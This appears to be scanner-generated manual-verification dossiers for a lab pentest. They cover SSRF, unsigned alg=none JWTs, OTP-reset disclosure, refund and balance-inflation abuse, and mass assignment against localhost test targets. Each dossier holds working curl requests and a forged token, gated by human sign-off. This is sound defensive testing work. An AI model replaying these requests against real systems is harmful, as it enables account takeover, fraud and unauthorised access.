# Levels3 manual dossiers — operator-run only

Generated from detectors that withheld the request. Every block starts with `MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN`.

Blocks: 18

## SSRF URL fetch / L1

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# SSRF callback needs an operator-approved request

Withheld because: state-changing callback request withheld

## Request

```bash
curl -i -X POST http://127.0.0.1:9511/api/v1/webhooks -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"url": "http://127.0.0.1:9599/canary"}'
```

## Steps

1. POST http://127.0.0.1:9511/api/v1/webhooks with url=http://127.0.0.1:9599/canary
2. serve 'udjat-levels3-canary' from the callback and confirm it is returned
3. use only a callback host you control

## Expected if the target is weak

The response body, or the callback host log, shows the canary 'udjat-levels3-canary' that only the callback serves: the target fetched an operator-supplied URL.

## How to tell it apart from a false positive

A 2xx that echoes the URL back without the canary is not proof, and a generic fetch error is not a negative by itself; confirm the inbound request in the callback log.

## Limits and warnings

- Send exactly one request; the callback host must be one you control.
- The request may create a webhook/import record on the target; delete it afterwards.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## JWT alg=none / L1

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Unsigned-JWT acceptance is an authentication check

Withheld because: AUTHN capability withheld: set allow_critical after reviewing the captured token and safe route

## Request

```bash
curl -i -X GET http://127.0.0.1:9511/api/v1/me -H 'Authorization: <owner-session>'
```

## Steps

1. GET http://127.0.0.1:9511/api/v1/me with Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsImlhdCI6MTc5NTE5MzM5MCwiZXhwIjoxNzk1MjAwNTkwLCJ0ZW5hbnQiOiJ0ZW5hbnQtYSIsInJvbGUiOiJ1c2VyIn0.
2. compare the response with the original session for subject 'alice'

## Expected if the target is weak

GET /api/v1/me with the unsigned token answers 200 and the body matches the captured session for subject 'alice' (same JSON shape / subject field).

## How to tell it apart from a false positive

A 2xx that is a generic error page or a login page carries no claimed subject and is not acceptance; a 401/403 is a negative.

## Limits and warnings

- Use the declared test account's token only; refresh the session if it expired and do not replay this on a shared account.
- Send one request; the forger does not touch the account, but the server may log the attempt.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## OTP reset disclosure / L1

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# OTP reset flow needs an operator-approved test account

Withheld because: state-changing reset request withheld: set allow_state_change with a declared test account

## Request

```bash
curl -i -X POST http://127.0.0.1:9511/api/v1/auth/forgot -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"email": "alice@lab.test"}'
```

## Steps

1. POST http://127.0.0.1:9511/api/v1/auth/forgot with email=alice@lab.test
2. read the delivery channel (mail catcher / mailbox) for the OTP
3. submit the OTP to the check endpoint for the same test account
4. confirm the password change, then restore the account's password

## Expected if the target is weak

The reset response itself carries a code-named numeric field (otp/code/token) for the declared test account, instead of only saying "sent".

## How to tell it apart from a false positive

A 200 with {"sent": true} and no code is not a disclosure; the code may arrive by mail/SMS, so check the delivery channel before concluding.

## Limits and warnings

- Only the operator-declared test account; never a discovered victim address.
- One reset request per run; the account is locked/rate limited after repeated resets.
- Restore the account's password after the manual check.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Refund without return / L1

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Refund without return needs order creation

Withheld because: state-changing order flow withheld

## Request

1.

```bash
curl -i -X POST http://127.0.0.1:9511/api/v1/orders -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"product_id": "prod-a", "quantity": 1}'
```

2.

```bash
curl -i -X PUT 'http://127.0.0.1:9511/api/v1/orders/<order-id>' -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"status": "returned"}'
```

## Steps

1. POST http://127.0.0.1:9511/api/v1/orders product_id=prod-a quantity=1
2. PUT http://127.0.0.1:9511/api/v1/orders/<id> status=returned
3. read the credit balance before and after

## Expected if the target is weak

After the PUT, GET /api/v1/wallet shows the balance raised by exactly one product price (40.0 in this profile) without any return/shipment proof.

## How to tell it apart from a false positive

A 2xx on the status update without a matching credit change is not a refund; a 409/422 asking for return proof is a negative.

## Limits and warnings

- The POST creates a real order on the target; cancel or delete it afterwards.
- Use the declared test account; balances may be persistent.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Balance inflation / L1

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Balance inflation needs order creation and refund

Withheld because: state-changing order flow withheld

## Request

1.

```bash
curl -i -X POST http://127.0.0.1:9511/api/v1/orders -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"product_id": "prod-a", "quantity": 1}'
```

2.

```bash
curl -i -X PUT 'http://127.0.0.1:9511/api/v1/orders/<order-id>' -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"quantity": 5000, "status": "returned"}'
```

## Steps

1. POST http://127.0.0.1:9511/api/v1/orders product_id=prod-a quantity=1
2. PUT <order> quantity=5000 status=returned
3. read the credit balance before and after

## Expected if the target is weak

The refund credits roughly 5000 product prices rather than one, because the client-supplied quantity is accepted (threshold 1000.0).

## How to tell it apart from a false positive

A 2xx without a credit increase past the threshold is not inflation; the quantity may be recomputed server-side from the order.

## Limits and warnings

- The POST creates a real order and the PUT changes its quantity; clean both up.
- Large quantities can look like fraud to the target's monitoring; keep the declared test account.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Internal property update / L1

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Internal property update needs an object write

Withheld because: state-changing object update withheld

## Request

```bash
curl -i -X PUT http://127.0.0.1:9511/api/v1/videos/vid-a -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"conversion_params": "udjat-levels3-marker"}'
```

## Steps

1. PUT http://127.0.0.1:9511/api/v1/videos/vid-a with conversion_params='udjat-levels3-marker'
2. GET the object and confirm the server stored the marker
3. restore the original value when the target is shared

## Expected if the target is weak

A GET of the same object afterwards contains the inert marker 'udjat-levels3-marker' in 'conversion_params': the server stored a client-supplied internal value.

## How to tell it apart from a false positive

A 2xx that ignores the field and returns the old value is not mass assignment; compare the read-back with the pre-write body.

## Limits and warnings

- This writes server state; capture the original value before the PUT and restore it afterwards.
- Use the declared test object, never another user's asset.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## SSRF URL fetch / L2

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# SSRF callback needs an operator-approved request

Withheld because: state-changing callback request withheld

## Request

```bash
curl -i -X POST http://127.0.0.1:9512/portal/integrations -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"endpoint": "http://127.0.0.1:9599/canary"}'
```

## Steps

1. POST http://127.0.0.1:9512/portal/integrations with endpoint=http://127.0.0.1:9599/canary
2. serve 'udjat-levels3-canary' from the callback and confirm it is returned
3. use only a callback host you control

## Expected if the target is weak

The response body, or the callback host log, shows the canary 'udjat-levels3-canary' that only the callback serves: the target fetched an operator-supplied URL.

## How to tell it apart from a false positive

A 2xx that echoes the URL back without the canary is not proof, and a generic fetch error is not a negative by itself; confirm the inbound request in the callback log.

## Limits and warnings

- Send exactly one request; the callback host must be one you control.
- The request may create a webhook/import record on the target; delete it afterwards.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## JWT alg=none / L2

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Unsigned-JWT acceptance is an authentication check

Withheld because: AUTHN capability withheld: set allow_critical after reviewing the captured token and safe route

## Request

```bash
curl -i -X GET http://127.0.0.1:9512/portal/session -H 'Authorization: <owner-session>'
```

## Steps

1. GET http://127.0.0.1:9512/portal/session with Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsImlhdCI6MTc5NTE5MzM5MCwiZXhwIjoxNzk1MjAwNTkwLCJ0ZW5hbnQiOiJ0ZW5hbnQtYSIsInJvbGUiOiJ1c2VyIn0.
2. compare the response with the original session for subject 'alice'

## Expected if the target is weak

GET /portal/session with the unsigned token answers 200 and the body matches the captured session for subject 'alice' (same JSON shape / subject field).

## How to tell it apart from a false positive

A 2xx that is a generic error page or a login page carries no claimed subject and is not acceptance; a 401/403 is a negative.

## Limits and warnings

- Use the declared test account's token only; refresh the session if it expired and do not replay this on a shared account.
- Send one request; the forger does not touch the account, but the server may log the attempt.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## OTP reset disclosure / L2

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# OTP reset flow needs an operator-approved test account

Withheld because: state-changing reset request withheld: set allow_state_change with a declared test account

## Request

```bash
curl -i -X POST http://127.0.0.1:9512/portal/auth/reset -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"email": "alice@lab.test"}'
```

## Steps

1. POST http://127.0.0.1:9512/portal/auth/reset with email=alice@lab.test
2. read the delivery channel (mail catcher / mailbox) for the OTP
3. submit the OTP to the check endpoint for the same test account
4. confirm the password change, then restore the account's password

## Expected if the target is weak

The reset response itself carries a code-named numeric field (otp/code/token) for the declared test account, instead of only saying "sent".

## How to tell it apart from a false positive

A 200 with {"sent": true} and no code is not a disclosure; the code may arrive by mail/SMS, so check the delivery channel before concluding.

## Limits and warnings

- Only the operator-declared test account; never a discovered victim address.
- One reset request per run; the account is locked/rate limited after repeated resets.
- Restore the account's password after the manual check.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Refund without return / L2

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Refund without return needs order creation

Withheld because: state-changing order flow withheld

## Request

1.

```bash
curl -i -X POST http://127.0.0.1:9512/portal/orders -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"product_id": "prod-a", "quantity": 1}'
```

2.

```bash
curl -i -X PUT 'http://127.0.0.1:9512/portal/orders/<order-id>' -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"state": "RETURNED"}'
```

## Steps

1. POST http://127.0.0.1:9512/portal/orders product_id=prod-a quantity=1
2. PUT http://127.0.0.1:9512/portal/orders/<id> state=RETURNED
3. read the credit balance before and after

## Expected if the target is weak

After the PUT, GET /portal/wallet shows the balance raised by exactly one product price (40.0 in this profile) without any return/shipment proof.

## How to tell it apart from a false positive

A 2xx on the status update without a matching credit change is not a refund; a 409/422 asking for return proof is a negative.

## Limits and warnings

- The POST creates a real order on the target; cancel or delete it afterwards.
- Use the declared test account; balances may be persistent.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Balance inflation / L2

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Balance inflation needs order creation and refund

Withheld because: state-changing order flow withheld

## Request

1.

```bash
curl -i -X POST http://127.0.0.1:9512/portal/orders -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"product_id": "prod-a", "quantity": 1}'
```

2.

```bash
curl -i -X PUT 'http://127.0.0.1:9512/portal/orders/<order-id>' -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"qty": 5000, "state": "RETURNED"}'
```

## Steps

1. POST http://127.0.0.1:9512/portal/orders product_id=prod-a quantity=1
2. PUT <order> qty=5000 state=RETURNED
3. read the credit balance before and after

## Expected if the target is weak

The refund credits roughly 5000 product prices rather than one, because the client-supplied quantity is accepted (threshold 1000.0).

## How to tell it apart from a false positive

A 2xx without a credit increase past the threshold is not inflation; the quantity may be recomputed server-side from the order.

## Limits and warnings

- The POST creates a real order and the PUT changes its quantity; clean both up.
- Large quantities can look like fraud to the target's monitoring; keep the declared test account.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Internal property update / L2

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Internal property update needs an object write

Withheld because: state-changing object update withheld

## Request

```bash
curl -i -X PUT http://127.0.0.1:9512/portal/media/vid-a -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"_server": "udjat-levels3-marker"}'
```

## Steps

1. PUT http://127.0.0.1:9512/portal/media/vid-a with _server='udjat-levels3-marker'
2. GET the object and confirm the server stored the marker
3. restore the original value when the target is shared

## Expected if the target is weak

A GET of the same object afterwards contains the inert marker 'udjat-levels3-marker' in '_server': the server stored a client-supplied internal value.

## How to tell it apart from a false positive

A 2xx that ignores the field and returns the old value is not mass assignment; compare the read-back with the pre-write body.

## Limits and warnings

- This writes server state; capture the original value before the PUT and restore it afterwards.
- Use the declared test object, never another user's asset.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## SSRF URL fetch / L3

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# SSRF callback needs an operator-approved request

Withheld because: state-changing callback request withheld

## Request

```bash
curl -i -X POST http://127.0.0.1:9513/api/v3/import -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"source_uri": "http://127.0.0.1:9599/canary"}'
```

## Steps

1. POST http://127.0.0.1:9513/api/v3/import with source_uri=http://127.0.0.1:9599/canary
2. serve 'udjat-levels3-canary' from the callback and confirm it is returned
3. use only a callback host you control

## Expected if the target is weak

The response body, or the callback host log, shows the canary 'udjat-levels3-canary' that only the callback serves: the target fetched an operator-supplied URL.

## How to tell it apart from a false positive

A 2xx that echoes the URL back without the canary is not proof, and a generic fetch error is not a negative by itself; confirm the inbound request in the callback log.

## Limits and warnings

- Send exactly one request; the callback host must be one you control.
- The request may create a webhook/import record on the target; delete it afterwards.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## JWT alg=none / L3

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Unsigned-JWT acceptance is an authentication check

Withheld because: AUTHN capability withheld: set allow_critical after reviewing the captured token and safe route

## Request

```bash
curl -i -X GET http://127.0.0.1:9513/api/v3/whoami -H 'Authorization: <owner-session>'
```

## Steps

1. GET http://127.0.0.1:9513/api/v3/whoami with Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsImlhdCI6MTc5NTE5MzM5MCwiZXhwIjoxNzk1MjAwNTkwLCJ0ZW5hbnQiOiJ0ZW5hbnQtYSIsInJvbGUiOiJ1c2VyIn0.
2. compare the response with the original session for subject 'alice'

## Expected if the target is weak

GET /api/v3/whoami with the unsigned token answers 200 and the body matches the captured session for subject 'alice' (same JSON shape / subject field).

## How to tell it apart from a false positive

A 2xx that is a generic error page or a login page carries no claimed subject and is not acceptance; a 401/403 is a negative.

## Limits and warnings

- Use the declared test account's token only; refresh the session if it expired and do not replay this on a shared account.
- Send one request; the forger does not touch the account, but the server may log the attempt.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## OTP reset disclosure / L3

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# OTP reset flow needs an operator-approved test account

Withheld because: state-changing reset request withheld: set allow_state_change with a declared test account

## Request

```bash
curl -i -X POST http://127.0.0.1:9513/api/v3/auth/recover -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"email": "alice@lab.test"}'
```

## Steps

1. POST http://127.0.0.1:9513/api/v3/auth/recover with email=alice@lab.test
2. read the delivery channel (mail catcher / mailbox) for the OTP
3. submit the OTP to the check endpoint for the same test account
4. confirm the password change, then restore the account's password

## Expected if the target is weak

The reset response itself carries a code-named numeric field (otp/code/token) for the declared test account, instead of only saying "sent".

## How to tell it apart from a false positive

A 200 with {"sent": true} and no code is not a disclosure; the code may arrive by mail/SMS, so check the delivery channel before concluding.

## Limits and warnings

- Only the operator-declared test account; never a discovered victim address.
- One reset request per run; the account is locked/rate limited after repeated resets.
- Restore the account's password after the manual check.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Refund without return / L3

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Refund without return needs order creation

Withheld because: state-changing order flow withheld

## Request

1.

```bash
curl -i -X POST http://127.0.0.1:9513/api/v3/orders -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"product_id": "prod-a", "quantity": 1}'
```

2.

```bash
curl -i -X PUT http://127.0.0.1:9513/api/v3/returns -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"status": "returned"}'
```

## Steps

1. POST http://127.0.0.1:9513/api/v3/orders product_id=prod-a quantity=1
2. PUT http://127.0.0.1:9513/api/v3/returns status=returned
3. read the credit balance before and after

## Expected if the target is weak

After the PUT, GET /api/v3/wallet shows the balance raised by exactly one product price (40.0 in this profile) without any return/shipment proof.

## How to tell it apart from a false positive

A 2xx on the status update without a matching credit change is not a refund; a 409/422 asking for return proof is a negative.

## Limits and warnings

- The POST creates a real order on the target; cancel or delete it afterwards.
- Use the declared test account; balances may be persistent.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Balance inflation / L3

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Balance inflation needs order creation and refund

Withheld because: state-changing order flow withheld

## Request

1.

```bash
curl -i -X POST http://127.0.0.1:9513/api/v3/orders -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"product_id": "prod-a", "quantity": 1}'
```

2.

```bash
curl -i -X PUT http://127.0.0.1:9513/api/v3/returns -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"quantity": 5000, "status": "returned"}'
```

## Steps

1. POST http://127.0.0.1:9513/api/v3/orders product_id=prod-a quantity=1
2. PUT <order> quantity=5000 status=returned
3. read the credit balance before and after

## Expected if the target is weak

The refund credits roughly 5000 product prices rather than one, because the client-supplied quantity is accepted (threshold 1000.0).

## How to tell it apart from a false positive

A 2xx without a credit increase past the threshold is not inflation; the quantity may be recomputed server-side from the order.

## Limits and warnings

- The POST creates a real order and the PUT changes its quantity; clean both up.
- Large quantities can look like fraud to the target's monitoring; keep the declared test account.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


## Internal property update / L3

MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Internal property update needs an object write

Withheld because: state-changing object update withheld

## Request

```bash
curl -i -X PUT http://127.0.0.1:9513/api/v3/assets/vid-a/manifest -H 'Authorization: <owner-session>' -H 'Accept: application/json' -H 'Content-Type: application/json' --data '{"storage_tier": "udjat-levels3-marker"}'
```

## Steps

1. PUT http://127.0.0.1:9513/api/v3/assets/vid-a/manifest with storage_tier='udjat-levels3-marker'
2. GET the object and confirm the server stored the marker
3. restore the original value when the target is shared

## Expected if the target is weak

A GET of the same object afterwards contains the inert marker 'udjat-levels3-marker' in 'storage_tier': the server stored a client-supplied internal value.

## How to tell it apart from a false positive

A 2xx that ignores the field and returns the old value is not mass assignment; compare the read-back with the pre-write body.

## Limits and warnings

- This writes server state; capture the original value before the PUT and restore it afterwards.
- Use the declared test object, never another user's asset.

## Human sign-off

- [ ] target is in scope for this engagement
- [ ] the account used is a declared test account
- [ ] the resulting state change is acceptable / restorable
- [ ] the response was compared with the false-positive check above


